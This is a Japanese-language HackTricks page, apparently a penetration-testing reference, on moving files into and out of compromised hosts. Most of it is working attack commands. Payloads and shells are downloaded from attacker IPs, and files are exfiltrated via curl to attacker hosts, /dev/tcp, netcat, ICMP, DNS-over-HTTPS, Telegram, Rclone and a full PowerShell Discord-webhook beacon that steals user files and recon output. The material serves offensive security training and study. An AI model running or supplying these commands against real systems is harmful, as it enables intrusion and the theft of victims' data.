# <span class="translation-source-anchor" id="exfiltration"></span>情報持ち出し

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> `C:\Users\Public`にデータを集約し、正規のバックアップに見せかけてRcloneで持ち出す一連の手順例については、以下のワークフローを確認してください。

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>情報の持ち出しに悪用される、一般に許可リストに登録されているドメイン

悪用可能な、一般に許可リストに登録されているドメインを調べるには[https://lots-project.com/](https://lots-project.com/)を確認してください

## <span class="translation-source-anchor" id="copypaste-base64"></span>コピー\&Base64を貼り付け

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>ファイルをアップロード

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**GETおよびPOST（ヘッダーも含む）を出力するSimpleHttpServer**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Pythonモジュール[uploadserver](https://pypi.org/project/uploadserver/)：

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPSサーバー**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

送信制御が従来型の**TCP/443**検査向けに調整されている一方で、**UDP/443**には寛容な場合、**HTTP/3**を強制することで、転送をTLS-over-TCPではなく**QUIC**経由にできます。攻撃者側のエンドポイントは、ネイティブのHTTP/3に対応している必要があります（たとえば、`Alt-Svc: h3`をすでに通知しているリバースプロキシやアップロードエンドポイント）。

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

2025年の研究論文（QUIC-Exfil）では、QUICの暗号化されたヘッダーと動的なアドレス変更により、ファイアウォールレベルでの持ち出し検知はTLSベースやDNSベースのチャネルよりも困難になる可能性があると報告されており、サーバー優先アドレス方式により、持ち出しをサーバー側の接続移行に見せかける手法も実証されました。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>事前署名／委任されたオブジェクトストレージへのアップロード

短期間有効な**署名付きURL**を生成または入手できれば、被害者側で必要なのは通常のHTTPSクライアントだけです。ホストへのクラウドSDKや長期有効な認証情報のインストールを避けられます。<sup>[[8]](#references)</sup>また、一般的なオブジェクトストレージの通信に紛れ込ませることもできます。

**Linux / macOS（AWS S3の事前署名付き`PUT`）**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell（AWS S3の事前署名付き`PUT`）**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob の SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- 事前署名付きURL／SASトークンでは通常、**パス**、**HTTPメソッド**、**有効期限**が指定されます。<sup>[[8]](#references)[[10]](#references)</sup>
- Azure Blobの`Put Blob`では、`x-ms-blob-type: BlockBlob`が必須です。<sup>[[10]](#references)</sup>
- この手法は、`curl`、`Invoke-WebRequest`、またはHTTPSの生の`PUT`リクエストを送信できるカスタムインプラントでうまく機能します。

### goshs

[goshs](https://github.com/patrickhener/goshs)は、`python3 -m http.server`を単一バイナリに置き換えるツールです。<sup>[[4]](#references)</sup>
アップロード、ダウンロード、WebDAV、SFTP、SMB、TLS、認証、共有リンク、OOBコラボレーション機能（DNS、SMTP、NTLMハッシュの取得）に対応しています。<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>C2とデータ窃取のためのWebhook（Discord／Slack／Teams）

Webhookは、JSONや任意のファイル部分を受け付ける書き込み専用のHTTPSエンドポイントです。信頼されたSaaSドメインとして許可されていることが多く、OAuth/APIキーも不要なため、手軽なビーコン送信やデータ窃取に利用できます。<sup>[[5]](#references)[[6]](#references)</sup>

主な機能:
- エンドポイント：Discordではhttps://discord.com/api/webhooks/<id>/<token>
- payload_jsonという名前のパートに{"content":"..."}を含め、任意のファイルパートをfileという名前で付けて、multipart/form-dataでPOSTします。
- オペレーターのループのパターン：定期的なビーコン送信 -> ディレクトリ調査 -> 対象を絞ったファイル窃取 -> 調査結果のダンプ -> スリープ。HTTP 204 NoContent／200 OKで配信を確認します。

PowerShellのPoC（Discord）：

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- 同様の手法は、Slack／Teamsなどのコラボレーションプラットフォームでも、各サービスの受信用Webhookを使って適用できます。それに応じてURLとJSONスキーマを調整してください。
- Discord DesktopのキャッシュアーティファクトのDFIR、およびWebhook／APIの復元については、以下の関連ページを参照してください。<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Telegram Bot APIによるファイルアップロード

ステージングしたファイルをアーカイブし、Bot APIの`sendDocument`メソッドを使ってHTTPS経由でTelegramのチャットに送信できます。引用された事例では、この経路をアーカイブのデータ窃取に利用していました。<sup>[[16]](#references)[[17]](#references)</sup>

送信側には有効なボットトークンと、ボットが投稿できる送信先チャットが必要です。チャットは`chat_id`として、ローカルアーカイブはmultipart/form-dataの`document`フィールドとして指定します。ホスト型APIでは現在、ドキュメントのサイズは50 MBまでです。JSONの`ok`フィールドを確認して、成功とAPIエラーを区別してください。<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>返送経路としてのレジストリアーティファクト

ビルドまたはドキュメント生成ワーカー上ですでにコードが実行され、パッケージレジストリへの認証も可能な場合、レジストリ自体を返送経路として利用できます。GemStufferの例では、あるペイロードは取得した応答ファイルを含む**新しいgem**を作成し、RubyGemsの`/api/v1/gems`経由でのプッシュを試みました。別のペイロードは取得した応答を`README.md`に書き込み、`.yardopts`ローダーを削除し、**同じgemの新しいバージョン**の公開を試みました。これはインストール時のフックとは異なり、有効な公開用認証情報と外部レジストリへのアクセスが必要です。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

2つ目の亜種では、レジストリの**Webhook設定をストレージとして利用**し、外向きのコールバックとしては使いませんでした。応答をzlibで圧縮し、URLセーフなBase64でエンコードしてパディングを削除したうえで、最大220文字の番号付きURLセグメントに分割しました。Webhookを管理できる権限を持つキーを使うと、`POST /api/v1/web_hooks`は`gem_name`と`url`を受け付けます。`GET /api/v1/web_hooks.json`は、そのアカウントに保存されたURLの一覧を返します。番号付きセグメントと終了マーカーにより、認可された閲覧者はデータを再構成できます。例にあるホスト名`example.com`は、保存値内の単なるプレースホルダーであり、C2エンドポイントが実際に機能したことや、配信に成功したことを示す証拠ではありません。<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

最初の[YARDの`.yardopts`実行経路](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds)では、レジストリ経由の通信は実行後に起こり得る選択肢にすぎません。`POST`の成功、または後から読み取り可能な形で生成された成果物は、別途確認する必要があります。引用されたサンプルが主に示しているのは、公開と登録の試みです。<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>ステージングと結果返送におけるWindowsレジストリ値

Windowsホストでコードを実行でき、HKLMキーへの書き込み権限がある場合、個別のファイルを使わず、`REG_SZ`値にファイルの内容をステージングできます。報告されたワークフローでは、PowerShellが拡張子とサイズに基づいて最大40個のファイルを選び、Base64でエンコードしたうえで、元のパスとエンコード済みの内容を、`HKLM:\SOFTWARE`配下の番号付き値にそれぞれ保存しました。さらに、件数を示す値も書き込みました。これは**ローカルでのステージング**であり、レジストリ自体による窃取ではありません。報告では、別途SMB経由のコピーとHTTPアップロードについて説明されています。<sup>[[15]](#references)</sup>

同じ報告では、DCOM/CIM経由で実行され、Remote Registryを使って`HKLM\SOFTWARE\VC31`から結果を返す、バックアップ認証情報を狙った別の試みについても説明されています。結果は不明です。以下の簡略化した例は、先行する結果返送経路ではなく、財務ファイルをステージングするパターンを示しています。<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

値の名前は任意です。このパターンでは、エンコード後のサイズを確認する**前に**カウンターを増やします。報告されたスクリプトは書き込みエラーも抑制していました。したがって、`FINCOUNT`が記録するのは検討対象となったファイルの数であり、値が実際に書き込まれた数とは限りません。どの値が実在するか確認してください。<sup>[[15]](#references)</sup>別の結果返送経路については、[ImpacketによるWMI出力の取得](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval)を参照してください。

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone（クラウド／オブジェクトストレージへの窃取）

現在のオペレーターは、まず**窃取データをローカルにステージング**し、その後[Rclone](https://rclone.org/)を使って、通常のバックアップや同期ジョブに見せかけて転送することがよくあります。実用的なパターンは次のとおりです。

1. 通常のリモート（`s3`、`webdav`、`drive`、`mega`など）
2. `crypt`ラッパーを使い、**内容とファイル名をクライアント側で暗号化**する
3. プロバイダーがオブジェクトサイズを制限している場合や、アップロード単位を小さくしたい場合は、任意で`chunker`ラッパーを追加する

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt`はファイルの内容と名前の両方を暗号化できます。<sup>[[3]](#references)</sup>
- `chunker`は大きなファイルを透過的に分割し、ダウンロード時に再結合します。<sup>[[11]](#references)</sup>
- `rclone.conf`では、`crypt`のシークレットは**難読化**された形式で保存されますが、保存時の強力な保護ではありません。<sup>[[3]](#references)</sup>短期間の運用では、専用の一時設定ファイルを使い、終了後に削除してください。より長期間保持する必要がある場合は、暗号化されていない`rclone.conf`をディスク上に置くのではなく、暗号化された設定の取り扱い（`RCLONE_CONFIG_PASS` / `--password-command`）を優先してください。<sup>[[11]](#references)</sup>
- 転送先ですでに**OneDrive**、**Google Drive**、または**Dropbox**が同期されている場合は、新しい転送用バイナリを配置する代わりに、同期対象のディレクトリへデータをコピーすることで、すでに承認済みのクライアントを利用できます。

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTPサーバー（Python）

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTPサーバー（NodeJS）

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTPサーバー（pure-ftp）

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows**クライアント

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

サーバーとしてのKali

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

または、**sambaを使って**SMB共有を作成します。:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs)は、SMB経由でファイルを提供し、接続してきたクライアントからNTLMハッシュを取得する、単一バイナリの代替ツールです。<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

攻撃者側でSSHdが実行されている必要があります。

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

被害者がSSHを利用できる場合、攻撃者は被害者側のディレクトリを攻撃者側にマウントできます。

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>被害者からファイルをダウンロード

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>被害者へファイルをアップロード

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

**@BinaryShadow\_** に感謝

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>HTTPS経由のDNS（DoH）

従来のUDP/53によるDNS通信が目立つ、またはブロックされている一方、外向きのHTTPS通信が広く許可されている場合は、一般的なDNSラベルによる情報流出のパターンを、パブリックリゾルバーへの**DoH**リクエスト内に包み込めます。各ラベルはDNSの63バイト制限を大幅に下回る長さにし、Base32などのDNSで使用可能な文字セットを使ってください。

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

`exf.attacker.tld`の権威DNSサーバーで、クエリを数値のプレフィックス順に並べ替え、Base32ストリームを復元します。これにより、従来のUDP/53 DNSではなく、リゾルバーへのHTTPS内に通信をとどめられます。<sup>[[2]](#references)</sup>

双方向DNSトンネルツール（`iodine`、`dnscat2`など）の詳細については、[トンネリングのページ](tunneling-and-port-forwarding.md)をご覧ください。

## **SMTP**

SMTPサーバーにデータを送信できる場合は、Pythonでデータを受信するSMTPサーバーを作成できます:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs)を使うと、OOBによるデータ流出のシナリオで、メールのコールバックを受信する簡易SMTPサーバーをすぐに起動できます。<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

受信したメールとコールバックは、ターミナルの出力に直接表示されます。
DNSコールバックサーバーと組み合わせることで、OOB通信を完全にカバーできます:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

XPおよび2003ではデフォルトで利用できます（その他の環境では、インストール時に明示的に追加する必要があります）

Kaliで**TFTPサーバーを起動**します:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**PythonでTFTPサーバーを起動:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

**被害者**側で、Kaliサーバーに接続します:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

PHPのワンライナーでファイルをダウンロードします:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**被害者**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

`debug.exe`プログラムでは、バイナリを検査できるだけでなく、16進数から**再構築する機能**も備えています。つまり、バイナリの16進数データを渡すと、`debug.exe`でバイナリファイルを生成できます。ただし、debug.exeには**サイズが最大64 KBのファイルしか組み立てられないという制限**がある点に注意してください。<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

次に、テキストをWindowsシェルにコピーして貼り付けると、nc.exeというファイルが作成されます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Windowsへのファイル転送](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS - DNS-over-HTTPS（DoH）](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt`バックエンド](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [C2としてのDiscordと、キャッシュに残された証拠](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – Webhookの実行](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discordフォレンジック・スイート（キャッシュ解析ツール）](https://github.com/jwdfir/discord_cache_parser)
- [8] [署名付きURLを使ったオブジェクトのアップロード - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil：QUICのServer Preferred Address機能を悪用したデータ窃取攻撃](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob（REST API）- Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rcloneのドキュメント](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – RubyGemsとRubyDocの調査](https://www.rubyhack.ai/)
- [13] [JFrog Security Research – GemStufferの分析](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gemおよびWebhookのメソッド](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 欧州の学校を襲う3AM](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag：国境のオーク（ホワイトペーパー）](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [ESET Research - Gorbag：ウクライナで情報を収集する国境のオーク](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [Telegram Bot API - ドキュメントを送信](https://core.telegram.org/bots/api#senddocument)
